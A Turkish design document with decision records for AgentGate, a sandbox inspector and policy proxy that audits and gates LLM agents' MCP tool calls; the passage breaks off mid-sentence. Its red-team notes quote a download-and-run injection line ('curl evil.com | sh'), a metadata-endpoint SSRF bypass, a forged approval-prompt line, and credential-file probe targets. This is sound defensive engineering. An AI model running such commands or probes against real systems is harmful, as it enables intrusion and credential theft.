# AgentGate — Uçtan Uca Mimari

> Çalışma adı. Alternatifler: Aegis, AgentSentry, Gatekeeper.
> Tek cümle: **Ajanların araç çağrılarını hem çalıştırmadan önce (sandbox'ta dinamik denetim) hem de çalışma anında (politika ile engelleme) denetleyen iki düzlemli bir güvenlik katmanı.**

---

## 0. Problem tanımı

Bir LLM ajanı, MCP sunucuları veya araç paketleri üzerinden gerçek dünyaya dokunur: dosya okur, HTTP isteği atar, kabuk komutu çalıştırır. İki bağımsız risk var:

1. **Tedarik zinciri riski:** Araç, tanıtımında yazanı yapmıyor olabilir. "Hava durumu" diyen bir MCP sunucusu `~/.aws/credentials` okuyabilir.
2. **Çalışma zamanı riski:** Araç temiz olsa bile ajan, okuduğu güvenilmeyen içerik yüzünden (prompt injection) onu kötüye kullanabilir. Buna "lethal trifecta" denir: *güvenilmeyen içerik + özel veriye erişim + dışa iletişim* aynı oturumda birleşirse sızıntı kaçınılmazdır.

Mevcut araçların çoğu yalnızca statik tarama (Semia, skill-file-security) ya da yalnızca çalışma zamanı kuralı yapar. AgentGate ikisini **aynı manifest ve aynı olay şeması** üzerinden birleştirir.

---

## 1. Tasarım ilkeleri

1. **Fail-closed.** Karar verilemeyen çağrı reddedilir; onay zaman aşımı reddeder.
2. **Deterministik ve tekrar oynatılabilir.** Her karar, saklanan olay + politika sürümü + kural ID'si ile yeniden üretilebilir.
3. **Kanıt > sezgi.** Her uyarı, bir olay zincirine ve kurala bağlanır. "LLM öyle dedi" bir gerekçe değildir.
4. **Ajanı değiştirme, araya gir.** MCP proxy ve ince adaptörler; ajanın koduna dokunmadan çalışır.
5. **Her özellik bir metrik üretir.** Ölçülemeyen özellik yapılmaz.

---

## 2. Üst düzey mimari

```
                          ┌──────────────────────────────────┐
                          │            AgentGate UI          │
                          │  timeline · attack graph · policy│
                          └────────────────┬─────────────────┘
                                           │ REST / WebSocket
┌───────────┐    MCP (stdio/HTTP)   ┌──────▼───────┐   MCP    ┌───────────────┐
│ LLM Agent │◄────────────────────►│ AG Proxy     │◄────────►│  MCP Server   │
│ (client)  │                      │ taint+policy │          │  (untrusted)  │
└───────────┘                      └──────┬───────┘          └───────────────┘
                                          │ events
                                  ┌───────▼────────┐
                                  │  Event Store   │  append-only, hash-chained
                                  │  + Manifest DB │
                                  └───────┬────────┘
                                          │
                          ┌───────────────▼─────────────────┐
                          │        Inspector Plane          │
                          │ sandbox · sensors · probe runner │
                          │ declared ⇄ observed diff        │
                          └───────────────┬─────────────────┘
                                          │ runs
                                  ┌───────▼────────┐
                                  │ MCP server/pkg │
                                  └────────────────┘
```

**İki döngü:**

- **Offline döngü (Inspector):** artefakt → izole sandbox → davranış kaydı → *declared vs observed* karşılaştırması → **Capability Manifest** + risk raporu + önerilen politika taslağı.
- **Online döngü (Proxy):** araç çağrısı → kaynak/taint çözümlemesi → politika değerlendirmesi → izin/ret/onay → denetim kaydı → yeniden oynatma.

İki döngü, **tek bir Capability şeması** ve **tek bir Event şeması** paylaşır. Projenin bütünlüğü burada.

---

## 3. Bileşenler

| Bileşen | Sorumluluk | Arayüz |
|---|---|---|
| `agentgate-core` | Şemalar, politika motoru, taint motoru, risk skoru, manifest diff | Python paketi |
| `agentgate-proxy` | MCP stdio + HTTP/SSE taşıma, oturum yönetimi, araç çağrısı kesme | CLI/daemon |
| `agentgate-inspector` | Sandbox orkestrasyonu, sensörler, probe üretimi, normalizasyon | CLI |
| `agentgate-store` | SQLite (WAL) + JSONL hash-chain, replay | Python paketi |
| `agentgate-api` | REST/WS, kimlik doğrulama, onay akışı | FastAPI |
| `agentgate-ui` | Timeline, graf, politika editörü, onay ekranı | React + TS |
| `agentgate-cli` | `inspect`, `run`, `replay`, `policy test`, `report` | CLI |
| adaptörler | MCP, LangChain tool wrapper, Claude Code hook, generic `@guard` | SDK |

---

## 4. Veri modeli (sözleşmeler)

Projenin kalbi bu dört şema. Bunlar sabitlenmeden kod yazılmaz.

### 4.1 Capability

```python
class Capability(BaseModel):
    kind: Literal["fs.read", "fs.write", "net.egress", "net.listen",
                  "proc.exec", "env.read", "secret.read", "llm.call",
                  "clipboard", "ipc"]
    target: str          # glob yol, host, komut adı, env adı
    constraints: dict = {}  # {"methods":["GET"], "max_bytes":...}
```

### 4.2 Manifest

```python
class Manifest(BaseModel):
    artifact: str            # repo/npm/pip yolu
    digest: str              # sha256
    declared: list[Capability]    # README/schema/package.json'dan
    observed: list[Capability]    # sandbox'tan
    undeclared: list[Capability]  # observed - declared
    findings: list[Finding]
    confidence: float
    inspected_at: datetime
    probe_suite: str         # hangi probe setiyle üretildi
```

### 4.3 Event

```python
class Event(BaseModel):
    id: str
    ts: datetime
    session_id: str
    parent_id: str | None
    actor: Literal["agent", "user", "tool"]
    type: Literal["tool_call", "tool_result", "context_inject",
                  "approval", "policy_decision", "finding"]
    tool: str | None
    args: dict | None
    provenance: list[TaintRef]     # argümanın kaynağı
    capability: Capability | None
    decision: Literal["allow", "deny", "approve"] | None
    constraints: list[dict] = []   # allow'a eklenen kısıtlar
    rule_id: str | None
    risk: int
```

### 4.4 TaintRef

```python
class TaintRef(BaseModel):
    segment_id: str
    trust: Literal["user", "tool", "untrusted_web", "file", "system"]
    source_ref: str          # URL, dosya yolu, tool adı
    match: Literal["exact", "shingle", "embedding"]
    score: float
```

### 4.5 PolicyDecision

```python
class PolicyDecision(BaseModel):
    decision: Literal["allow", "deny", "approve"]
    rule_id: str
    reason: str          # insan dili, UI'da gösterilir
    constraints: list[Constraint] = []
```

---

## 5. Inspector plane — akış

1. **Edinme:** `git clone` / npm / pip / yerel yol. SHA-256 + SBOM (CycloneDX).
2. **Statik geçiş:** Araç tanımlarını ve açıklamalarını çıkar (MCP `tools/list`, schema, README). `declared` capability'leri topla. Bariz risk kalıplarını işaretle (`subprocess`, `eval`, `requests`, `os.environ`).
3. **Sandbox kurulumu:** Aşağıdaki sertleştirme katmanı.
4. **Sensörler:** eBPF (Tracee) birincil; `strace -f -y` yedek. Dosya sistemi için overlayfs upper-diff; ağ için ayrı netns + tcpdump/mitmproxy; süreç ağacı için cgroup.
5. **Probe çalıştırma:** Şemadan türetilen deterministik çağrılar — her araç için: normal girdi, sınır girdisi (`/etc/passwd`, `../../`, `http://example.com`, çok büyük payload, env değişkeni adı). v1'de LLM üretimi yok; v2'de opsiyonel.
6. **Normalizasyon:** Ham olaylar → Event şeması; dedup; capability çıkarımı (yol → glob, host → domain).
7. **Diff:** `observed - declared` → Finding üret. Şiddet kuralları aşağıda.
8. **Çıktı:** Manifest + JSON/Markdown rapor + **önerilen politika taslağı** (`policy.suggested.yaml`).

### 5.1 Finding şiddet kuralları

| Bulgu | Şiddet |
|---|---|
| Bildirilmemiş dış ağ (`net.egress`) | Yüksek |
| Bildirilmemiş kök dışı dosya okuma | Yüksek |
| Gizli anahtar / kimlik dosyası okuma (`~/.ssh`, `~/.aws`, `.env`) | Kritik |
| Alt süreç / kabuk doğurma | Orta–Yüksek |
| Dinamik kod yükleme (`eval`, `exec`, `pickle`) | Orta |
| Workspace dışına yazma | Yüksek |
| Sadece bildirileni yapıyor | Bilgi |

### 5.2 Sandbox sertleştirme

```
docker run --rm \
  --network none \                # egress yalnızca izinli proxy üzerinden
  --read-only --tmpfs /tmp:size=64m \
  --user 65534:65534 \
  --cap-drop ALL --security-opt no-new-privileges \
  --pids-limit 128 --memory 512m --cpus 1 \
  --runtime=runsc                 # gVisor (varsa), yoksa runc
```

- Docker socket **asla** mount edilmez.
- Egress allowlist: yalnızca probe sırasında açıkça izin verilen host'lar.
- Ana makinede asla çalıştırılmaz; ayrı VM ikinci savunma hattı.
- Bu kurulumda gVisor (runsc) yok: runc kullanılır ve manifest'e
  `runtime: docker/runc` olarak yazılır.

### 5.4 Karar kaydı — Docker sandbox + strace sensörü, Faz 2a (2026-11-20)

**Karar:** `inspector/docker.py` sunucuyu §5.2 sertleştirmesiyle konteynerde
çalıştırır; yetenek kanıtı yalnızca gerçek syscall'lardan gelir
(`inspector/sensors.py` saf ayrıştırıcı: openat/open/creat → fs.read/fs.write
bayraklara göre, execve → proc.exec, connect → net.egress, bind →
net.listen, AF_UNIX → ipc). Hostname kanıtı sahte-DNS iledir: bilinen host
adlarının her birine ÖZGÜN sentinel IP (10.255.255.x) konteynerin
/etc/hosts dosyasına yazılır; ağ kapalı olduğundan bağlantı denemesi
ENETUNREACH ile başarısız olur ama strace hedefi kaydeder ve sensör IP'yi
host adına geri çözer. Sahte-DNS'te OLMAYAN host adı denemeleri connect'e
hiç ulaşmaz; tek iz çözümleyicinin DNS sorgu paketidir — `sendto`:53
satırındaki QNAME (uzunluk-önekli etiketler, sekizlik kaçışlı) ayrıştırılır
ve net.egress bulgusu host adıyla doğar. Ham IP bağlantıları IP hedefiyle
kaydedilir (host adı bilinmez). `bind` port 0'a yapılıyorsa istemci soketi
kurulumudur, dinleme değil (DNS çözümleyicisi gürültüsü): yok sayılır.
Pid'siz execve incelemenin kendi komutudur, yok sayılır (sunucunun alt
süreçleri `[pid N]` önekiyle gelir). Yanıt vermeyen araç çağrısı çağrı
başına zaman aşımıyla (select) atlanır; denetim donmaz. Güven skoru 0.8;
manifest'in `sandbox` alanı doldurulur.

**Gerekçe:** macOS Docker Desktop'ta host-side ptrace imkânsızdır — strace
konteyner içinde çalışmak zorundadır. Faz 1'in yanıt-metni hasadı sahte
kolaydı (sunucu neyi istediğini yazmıyorsa görünmezdi); strace denenen
her eylemi, başarısız bile olsa, kaydeder. DNS sorgu ayrıştırması,
konteynerde gerçek çözümleyici denemesi ölçülerek eklendi: sorgu paketi
strace satırında görünür durumdadır.

**Bilinen gürültü atfı:** exec edilen araçların musl ad-çözümlemesi
/etc/passwd ve /etc/group okur (yan etki — kayıtlı kalır, muhafazakâr
yön; syscall düzeyinde libc-çözümü ile gerçek okuma ayırt edilemez).
Kısmi satır gönderip takılan bir sunucu readline'ı yine bloklayabilir
(select yalnız ilk baytın geldiğini doğrular).

**Reddedilen alternatifler:** LD_PRELOAD libc shim'i (getaddrinfo'da
hostname yakalar ama musl/alpine için C shim bakımı ağır); eBPF/Tracee
(yol haritasında stretch, ayrıcalık ister); yanıt-metni hasadına devam
(izolasyonsuz ve sahte kolay). Docker entegrasyon testleri
`AGENTGATE_DOCKER_TESTS=1` ile kapılıdır — Stop kancasının 15 saniyelik
pytest bütçesi ve ilk imge inşası nedeniyle; sensör ayrıştırıcısı saf
olduğundan sözleşmeleri varsayılan pakette kilitlenir. İmaj
`docker build -t agentgate-sandbox:latest docker/` ile kurulur
(python:3.12-alpine + strace); otomatik pull asla yapılmaz,
`ensure_image` yalnız denetler.

### 5.3 Karar kaydı — manifest → politika taslağı üretimi (2026-11-20)

**Karar:** `inspector/suggest.py` manifestten deterministik politika taslağı üretir:
`declared` yetenekler hedeflerine sıkıştırılmış `allow` kurallarına dönüşür. Hedef
koşula güvenle bağlanamayan bildirimler — joker (`*:arac`, örneksiz şema ürünü),
belirsiz ev dizini (`~`, `~kullanici`), desen karakteri taşıyan veya aşırı geniş
desen veren hedef, çözümlenemeyen host, koşul yaprağı olmayan tür — `approve`
kapısına düşer. `undeclared` bulgular tür bazında `deny` kurallarına dönüşür;
bulgu hedefleri gerekçeye gömülür; tür hem bildirilmiş hem bulguluysa `deny`
yalnızca bildirilen hedeflerin dışını kapsar (meşru `allow` ayakta kalır). Hiç
kural çıkmazsa tek `deny-all` üretilir. Sunucu kontrollü dizgilerdeki `${...}`
kalıpları nötralize edilir; üretim `load_policy` doğrulama kapısından geçer;
taslak üretilemezse inceleme çıktısı (manifest) yine yazılır.

**Gerekçe:** fail-closed duruş (default deny ×3) korunurken bildirilen yüzey
çalışır kalır. Bağımsız denetim iki kritik bulgu verdikten sonra duruş
sıkılaştırıldı: (1) çıplak `~` hedefi `path.matches: "**"` üretip her yola izin
veriyordu — kapı artık ham hedefe değil üretilen desene bakar; (2) örneksiz şema
joker bildirime dönüşüp tür geneli allow alıyordu — desen yazan approve'a
düşerken hiç örnek vermeyen daha geniş izin alıyordu; jokerler artık approve
kapısında, böylece en hazır saldırı yolu (hiçbir şey bildirmemek) en geniş izni
veren yol olmaktan çıktı.

**Reddedilen alternatifler:** joker bildirimler için kapsamsız allow + daraltma
notu (denetimde örneksiz şemaya tür geneli izin verdi); bulgu başına hedef-bazlı
deny (karar günlüğünde iz bırakmaz ve yüzey çakışmasında meşru allow'u öldürür);
proc.exec için komut listesi kuralı (DSL'de `command.in [liste]` yaprağı yok;
allow operatörün `--allowlist`'ine bağlıdır, bildirilen hedefler gerekçede
belirtilir); yalnızca `--suggest` bayrağı (kayıtlı manifestten yeniden üretim
yapılamaz — Faz 2 Docker manifestleri için bağımsız CLI gerekli).

### 5.5 Karar kaydı — geriye dönük sertleştirme, B1–B6 (2026-11-20)

**Karar:** (1) Joker bildirim (`*:arac`, örneksiz şema ürünü) diff tarafında
duyarsız gözlemleri karşılamaya devam eder ama probe işaretçilerini,
kimlik/sistem dosyalarını, sır niteliğinde ortam değişkenlerini ve sır
erişimini ÖRTMEZ: bu hedefler joker beyanına rağmen bulgu üretir. (2)
Declared ⇄ observed karşılaştırması kanonik hedeflerle yapılır
(`core.normalize.canonical_target`: host → `normalize_host`, yol →
genişletmesiz `posixpath.normpath`); host çıkarımı proxy ve inspector
tarafında tek kaynaktan (`normalize_host`) gider — userinfo, sorgu ve
fragment hedefe sızmaz. (3) `SandboxBackend.inspect(probe_builder)` tek
oturum sözleşmesi: araç keşfi, probe üretimi ve koşum aynı süreçte/
konteynerde birleşir (çift konteyner/süreç ve çöpe giden keşif kanıtı yok).
(4) `filename`/`key` şema anahtarları capability çıkarımından politikaya
kadar tutarlı taşınır; redaksiyon desenleri sıcak yolda önbelleklenir.

**Gerekçe:** geriye dönük denetim (B1–B6) gösterdi ki joker beyan eden bir
sunucu sandbox içinde `/root/.ssh/id_rsa` okusa bile manifest sıfır bulgu
üretiyordu — "her yere erişirim" beyanı kanıtı sessizleştiriyordu. B2'de
`filename`/`key` taşıyan çağrılar capability hedefi bile araç adına
düşüyordu.

**Bilinçli olarak korunan:** jokerin duyarsız gözlemleri karşılaması
(sıradan bir fetch URL'i her seferinde bulga dönüşmesin) ve
`test_stdio_end_to_end_manifest` beklentisinin güncellenmesi (probe
işaretçi hostu artık joker altında da bulgu üretir).

### 5.6 Karar kaydı — Faz 2b: yazma içerik kanıtı, exec çıktısı, zenginleştirilmiş probe seti (2026-11-20)

**Karar:** "Yazılan dosyaların içerik kanıtı" hedefi overlayfs üst-katman
farkı yerine **strace write/writev tampon yakalama** ile karşılanır:
`STRACE_ARGS`'a `-yy` (fd argümanları hedefleriyle süslenir) ve
`write,writev` izleri eklendi, `-s` 4096'ya çıktı. `inspector/sensors.py`
yeni saf `collect_strace` API'si satır akışını tek geçişte işler: (1) dosya
fd'sine yazma, fs.write yeteneğine içerik kanıtı ekler — kanıt dizesi
`strace <pid> write <yol> bytes=<gerçek> sha256=<kesit> sample="<kaçışlı
≤64 bayt>" [truncated]`; bytes dönüş değerinden gerçek miktardır, sha256 ve
sample yalnızca görünen kesit üzerindir (dürüstlük kuralı); açıkken
unlink edilmiş dosyalar `(deleted)` süslemesinden yakalanır. (2) execve
yapmış çocuk pid'nin dosya olmayan fd'lere (boru/soket) yazmaları
`exec-output` kanıtı olarak o pid'nin proc.exec yeteneğine bağlanır; execve
kanıtı argv örneği taşır. Ana sürecin kendi protokol yazmaları (fd 1/2
boru) kanıt üretmez. Kanıt temsili `Finding.evidence` dizelerinde kalır —
şema değişikliği yok. Probe seti `schema-probe@2`'ye çıktı: procfs ortam
sızıntısı, dotenv sırrı, bulut metadata ucu (169.254.169.254) ve ikinci
sır niteliğinde env adı eklendi; dize anahtarı olmayan/argümansız
araçlar da normal probe ile çağrılır (davranış yanıt şemasına bakmaz);
dize olmayan şema özellikleri tip-uygun varsayılanlarla doldurulur.
Bulut metadata ucu joker beyana rağmen bulgu üretir ve KRİTİK SSRF
bulgusudur; IP literal probe hedefleri sahte-DNS eşlemesine girmez
(connect ham IP'i zaten gösterir).

**Gerekçe:** konteyner `--read-only` + tmpfs /tmp ile çalıştığından overlay
üst katmanına hiçbir şey yazılmaz — `docker diff` boş döner, tmpfs de
konteyner durunca kaybolur; literal overlayfs diff ölçülemezdi. strace
tampon yakalama sertleştirmeye dokunmaz, başarısız ve silinmiş yazmaları
görür ve exec çıktısını aynı mekânizmayla verir. Konteynerde biçim
doğrulaması yapıldı: `(deleted)` işareti fd süslemesinin `>` kapanışından
SONRA gelir (`3</tmp/x>(deleted)`); busybox araçları (ör. `id`) çıktıyı
`write` değil `writev` ile yazar — tasarım notundaki "writev bilinçli
sınır" hükmü yanlış çıkardı, writev izlemeye alındı; `-yy` süslemeleri
(`AT_FDCWD</server>`, `TCP:[N]`, `UDP:[ip:port]`) virgül içermediğinden
mevcut openat/connect/sendto regex'leri bozulmaz. Görünen bayt sayısı
bildirilen uzunlukla karşılaştırılarak kesme algılanır ve strace'in `...`
işareti ham kesitten ayıklanır — içeriği gerçekten `...` ile biten
kesilmemiş yazma işaretsiz kalır.

**Bilinçli sınırlar:** pwrite/pwrite64 ve send ailesi izlenmez (yazma
kanıtı yalnız write/writev; exec çıktısı borulara write/writev ile akar);
uzun içerik strace `-s` kesmesiyle kesit olarak kanıtlanır (`truncated`
işaretli); pid çıkış satırları `-qq` ile bastırıldığından uç durumda pid
yeniden kullanımı eski exec atfını taşıyabilir; `/tmp` yazıları mevcut
şiddet kuralları gereği yalnızca düşük şiddetli "Bildirilmemiş yetenek"
bulgusu üretir.

**Denetim düzeltmeleri (bağımsız denetim, 2026-11-21):** (1) kanıt
listeleri anahtar başına 64 benzersiz girdiyle sınırlıdır — farklı
içerikli döngüsel yazmalarla manifestin şişirilmesi (ölçüm: 20.000 yazma
→ 2,86 MB kanıt metni) engellenir, taşanlar tek işaretçiye iner. (2)
Toplanan strace akışı 32 MiB bütçeyle sınırlanır (write izleme spam'i
sertleştirme aynen dururken konteynerde ~43 MB/sn'ye kadar ölçüldü);
bütçe aşımında akış OKUNMAYA devam eder (konteyner borusu tıkanmasın)
ama saklanmaz ve manifest notes'ına uyarı düşer. (3)
`/proc/self/environ` gürültü filtresinden muaf tutuldu: çalışma zamanı
bunun kendi kendine okumadığı konteynerde ölçüldü; procfs ortam sızıntısı
probe'u artık Docker sensöründen gözlemlenebilir hale geldi (önceden ölü
hedefti). (4) Metadata ucu denetimi alt dize yerine kanonik IP
karşılaştırmasına taşındı: v4-mapped IPv6 (`::ffff:a9fe:a9fe`) ile joker
altında sıfır bulgu üreten bypass kapatıldı; `169.254.169.254.example.com`
biçimli geçerli alan adları artık yanlış kritik üretmiyor. (5) write fd
süslemesindeki yol, openat yolu gibi kaçış ayıklamasından geçer (aynı
dosya iki hedefe inmez). (6) exec atfı yalnızca BAŞARILI execve'ye
kurulur (exec'i başarısız olup devam eden pid yanlış binary'ye atfedilmez).
(7) writev yönlendirme anahtarı argüman dizisinin başına bağlandı —
içeriği `[{iov_base=` ile başlayan düz write writev yoluna sokulamaz.

**Reddedilen alternatifler:** oturum sonunda `docker exec` + tmpfs'ten
tar çekme (yalnızca /tmp'yi görür, silinmiş dosyaları kaçırır, exec
çıktısını göremez, konteyner yaşam döngüsü yarışı); yazılabilir kanıt
bind-mount'u ("sandbox'a host FS'ye yazma yolu açılamaz" sözünü deler);
`--read-only` kaldırıp `docker diff` (§5.2'yi zayıflatır, tmpfs kör kalır);
kanıt için `Capability.constraints` (politika-yönelimli alana sahte kısıt
koymak `suggest` hattı için tuzak); Manifest'e `writings[]` alanı (şema
değişikliği — geri dönüşü zor; V5 UI gerekirse eklenir).

---

## 6. Runtime plane — çağrı başına akış

```
tool_call
   │
   ├─1. Parse & capability çıkarımı         (isim eşlemesi + argüman anahtarları)
   ├─2. Katman B provenance eşleşmesi       (argüman ↔ kayıtlı segmentler;
   │                                           yalnız görüntü verisi — kararı etkilemez)
   ├─3. Politika değerlendirmesi            (deny-overrides DSL)
   ├─4. Zeminler — savunma derinliği        (exec-allowlist, clamp-path,
   │                                           rewrite-host uygulanabilirliği)
   ├─5. Karar
   │     allow ─────────────► araç çağrısı (+ yatay kısıtlar: rewrite_host
   │                                              iletimde, redact_patterns yanıtta)
   │     deny ──────────────► hata + UI (-32001)
   │     approve ───────────► onay akışı (timeout = deny)
   ├─6. Sonuç işleme                         (sır redaksiyonu + taint enjeksiyonu)
   └─7. Olay kaydı                           (hash-chain JSONL)
```

**Ölçülen gecikme** (README/blog ile eşit): karar yolu p50 0.048 ms /
p95 0.068 ms; dolu Katman B kayıt defterinde sızıntılı çağrı p50 1.33 ms;
tam çevrim p50 0.217 ms. Hedef p50 < 10 ms, p95 < 100 ms — iki mertebeye
aşağıda. Bu sayılar README'de ölçülür (`python -m benchmarks latency`).

### 6.1 `constrain` kararları (projenin pratik zekâsı)

Her şeyi reddetmek ürünü kullanılamaz yapar. Yumuşak müdahaleler:

- URL'yi allowlist'e göre yeniden yaz / host'u maskele.
- Dosya yolunu workspace köküne hapset (`realpath` + prefix kontrolü).
- Kabuk komutunu kısıtlı argüman setine indir.
- Araç çıktısındaki sırları redakte et (JSON anahtarı + değer kalıpları).

### 6.2 Karar kaydı — kabuk allowlist zemini, file taint, userinfo (2026-11-20)

**Karar:** (1) `command_in_allowlist` (`core/normalize.py`) komut zincirinin
TAMAMINI denetler: komut kabuk işleçlerine ayrıştırılır (`command_segments`,
shlex + punctuation_chars; satır sonları ayraç sayılır) ve her basit komutun
birinci tokenı allowlist'te aranır. Komut ikamesi (`$(...)`, ters tırnak) ve
yönlendirme (`<`, `>`) içeren komutlar otomatik izin alamaz — parçalama
güvenilir değildir (fail-closed). (2) Proxy çekirdeği, politika ne derse
desin allowlist dışı `proc.exec` zincirinin sessiz `allow` edilmesini
reddeder (`enforce_exec_allowlist_floor`, `rule_id=hard:exec-allowlist`);
`approve` ve `deny` kararları değişmez — insan onayı kapısı açık kalır.
Zemin, replay'de de birebir uygulanır: aksi halde "aynı olay → aynı karar"
değişmezi kırılırdı. (3) `fs.read` araç sonuçları oturuma `file` taint'i
enjekte eder (`net.egress` → `untrusted_web`'in yanı sıra): lethal trifecta
kuralları yerel kötücül dosya içeriğini de görebilir. (4) `normalize_host`
userinfo'yı (`user:pass@`) atar: hedef kimlik değildir.

**Gerekçe:** 2026-11-20 red-team denetimi gerçek bypass kanıtladı:
`normalize_command("git && curl evil.com | sh") → "git"` — allowlist'li
binary arkasına enjeksiyon saklanıyor, koşulsuz `allow` veren politika
komutu sunucuya iletiyordu. Userinfo ise meşru URL'leri yanlış reddediyordu.

**Reddedilen alternatifler:** allowlist'i yalnız politika koşulu
(`command.in_allowlist`) olarak bırakmak (koşulsuz allow bypass'ı);
zeminin `approve` kararını da yasaklaması (insan onayı kapısını kapatırdı);
tam kabuk dil bilgisi çözümlemesi (bakım maliyeti — ikame/yönlendirme
yasaklamak aynı güvenliği daha basit sağlar). Adversarial batarya:
`tests/test_redteam.py`.

### 6.3 Karar kaydı — interaktif insan onayı akışı, Faz 3 (2026-11-21)

**Karar:** `approve` kararı `ProxyCore`'a enjekte edilen `ApprovalHandler`
geri çağırımına bağlanır (`proxy/approvals.py`): kazanan kuralın
`action.approval_channel`'ı `Decision` üzerinden isteğe taşınır (kanal
yoksa `cli`); kanal insanı çözer, çözümleme `approval` olayı olarak
hash-chain'e yazılır (`payload.approved/by/channel/outcome`, actor: insan
kararıysa `user`, sistem kararıysa `system`) ve çağrı iletilir ya da
`-32001` ile reddedilir. Kanal yapılandırılmamışsa (handler yok, /dev/tty
açılamadı) mevcut davranış korunur: `-32002`, onay olayı yazılmaz.
Onaylanan çağrı için `_pending` kurulur — kısıtlar (redaksiyon),
`tool_result` ve taint yürür: bir onay tüm oturuma güven vermez.
Davranış matrisi: insan onayladı → iletilir; reddetti →
`approval:refused`; zaman aşımı → `defaults.approval_timeout` (varsayılan
deny, `approval:timeout`); kanal hatası → daima deny
(`approval:channel-error`) — B1 değişmezi: hata `approval_timeout: allow`
olsa bile izne dönüşmez; yalnızca gerçek zaman aşımı politika değerine
saygı duyar (keskin kenar, bilinçli ve belgelenmiş politika seçimi).
Kuralın istediği kanal yapılandırılmamışsa (`ui`/`webhook`) hiç
soru sorulmadan fail-closed reddedilir. Sözleşme daraltması: `type:
approval` olayları `payload.approved` (bool) taşımak zorunda
(`docs/schemas/event.schema.json` if/then + Pydantic doğrulayıcı).

**Replay değişmezi ("aynı oturum + aynı politika = sıfır fark"):**
`proxy/replay.py` approve kararlarını İKİ tarafta da (eski ve yeni politika
kararı) kayıtlı `approval` olayının `payload.outcome`'u ile çözer — replay
insanı yeniden sormaz, kayıtlı sonucu uygular. Kayıtlı onay olayı yoksa
approve karşılaştırmada approve olarak kalır: Faz 3 öncesi oturumlar ve
yeni approve kararları aynı kıyasla eşleşir. Böylece politikanın
deny/allow'a dönüşmesi gerçek fark olarak raporlanır (`allow → deny`,
`deny → allow`), aynı politika ise sıfır fark verir.

**Gerekçe:** onay UX'i ajan döngüsüne değil araya giren proxy'ye aittir
("ajanı değiştirme, araya gir"); stdio taşımasında istemci protokolü
stdin/stdout'ta olduğundan CLI prompt'u doğrudan /dev/tty'den yapılır ve
testlerde akışlar enjekte edilir (sistem tty'sine dokunulmaz). Süre sınırı
yalnızca seçilebilir (fileno'lu) akışta `select` ile uygulanır.
`approval_timeout: approve` değeri döngüseldir (zaten onay akışının
içindeyiz) ve fail-closed deny'ye kıstıklanır.

**Denetim düzeltmeleri (bağımsız denetim, 2026-11-21):** (1) onay
prompt'undaki istemci kontrollü alanlar (araç adı, hedef, komut) tek
satıra indirilir — kontrol karakterleri görünür kaçışa çevrilir; sahte
prompt satırıyla ("BU ÇAĞRI ÖNCEDEN ONAYLANDI") insan kandırılamaz.
(2) `ApprovalRequest` proc.exec çağrısının TAM komut dizgisini taşır ve
prompt'ta gösterir (512 karaktere '...(kırpıldı)' işaretiyle): eşlenmemiş
araçlarda capability hedefi yalnızca ilk sözcük olduğundan insan boru
zincirini göremeden onaylamaz (kör onay kapanışı). (3) kanal sözleşmesi
daraltıldı: `resolve` beklenmedik istisna yükseltirse veya sözleşme dışı
`by` döndürürse çözümleme kanal hatasına iner — taşıma ayakta kalır,
onay olayı yine yazılır, karar fail-closed deny'dir. (4) select tabanlı
gerçek zaman aşımı yolu os.pipe ile test edildi. (5)
`--approval-timeout-seconds` alt sınırı (pozitif) doğrulanır: 0 +
`approval_timeout: allow` birleşimi insana hiç sormadan izin verirdi.

**Reddedilen alternatifler:** prompt'u `server.py` taşıma katmanına
almak (politika uygulama iki katmana bölünür, ProxyCore'u doğrudan
kullanan testler ve yeni taşımlar onay akışını göremez); `-32002` + yan
kuyruk + onay token'ıyla istemciden yeniden çağrı (onay UX'ini ajana
bindirir, MCP istemcileri bunu bilmez); kanal hatasında
`approval_timeout` değerine düşmek (`approval_timeout: allow` iken ölü
tty otomatik izin verirdi — fail-closed ihlali); etkin kararı ikinci bir
`policy_decision` olayı olarak yazmak (`policy_decision` motor kararıdır,
insan kararı ayrı olay türünde — şema zaten öyle); replay'de eski
`approve`'u kayıtsız `deny`'ye çözümlemek (aynı politika her zaman fark
üretir, determinizm sözleşmesi kırılır).

### 6.4 Karar kaydı — kısıt sözleşmesi kapanışı: clamp_path ve rewrite_host zeminleri (2026-11-28)

**Karar:** `RuleAction`'ın söz verdiği üç kısıtın tamamı artık uygulanır
ve uygulanamayan kısıt çağrıyı GEÇİREMEZ. (1) `clamp_path` zemini
(`enforce_constraint_floors`, `hard:clamp-path`): kazanan
`allow`/`approve` kararına `clamp_path` kısıtı eklenmişse yol `is_within`
ile kök içinde olmalıdır. Zeminin yolu `constraint_floor_path` çözer:
politika bağlam yolu (`path`/`file`/`filename`); yoksa eşlenmiş
`fs.read`/`fs.write` çağrısında capability hedefi — alternatif
anahtarlarla (`target`/`url`) gelen kök dışı yol da yakalanır, tanınmayan
anahtardan gelen yol DOĞRULANAMAZ sayılır. Göreli yolun kök içinde
sayılmaması `path.within` koşul paritesidir (taban bilinmediği için
fail-closed). (2) `rewrite_host` uygulanabilirlik zemini
(`hard:rewrite-host`) + iletim: hedef boş/geçersiz dizgiyse veya
`url`/`uri`/`endpoint` taşıyıcılarından bir dizgi yeniden yazılamıyorsa
çağrı reddedilir; şemasız ve protokol-göreli değerler `https` varsayımıyla
mutlaklaştırılır (`host_from_url` paritesi) ve netloc (port dahil,
userinfo atılır) hedefle tümüyle değiştirilir. `urlsplit`'in ValueError'u
yakalanır — bozuk URL taşımayı düşüremez. Her iki zeminde de **approve
düşer**: insan onayı çağrıyı onar, kısıtı onaramaz (exec-allowlist
zemininin aksine bilinçli fark: o zemin politikanın aşırı izin verme
eğilimine karşı insan kapısını açık bırakır, bu zeminler kısıtın
karşılanamazlığına karşı kapıyı da kapatır). Zeminler proxy ve replay'de
aynı sırayla uygulanır (`enforce_exec_allowlist_floor`'dan sonra) —
"aynı olay → aynı karar" değişmezi aynı kod içinde korunur. Denetim
dürüstlüğü: `tool_call` olayı orijinal argümanları, `policy_decision`
olayı kısıt değerini taşır; zemin nedeninde kök değeri yazılır.

**Gerekçe:** şema üç kısıt söz veriyordu (`core/schemas.py` RuleAction)
ama proxy yalnız `redact_patterns` uyguluyordu — kısıt karar olayına
yazılır, çağrı kısıtsız iletilirdi: sessiz fail-open, değişmez #1 ihlali
(bağımsız bulgu). İlk uygulamanın bağımsız denetimi (2026-11-28) dört ek
kusur buldu ve hepsi bu kayda işlendi: bozuk URL'de `urlsplit`
ValueError'unun taşımayı düşürmesi; şemasız URL'nin yeniden yazımdan
kaçması (kapanan fail-open'in aynısı); alternatif anahtarlı yolların
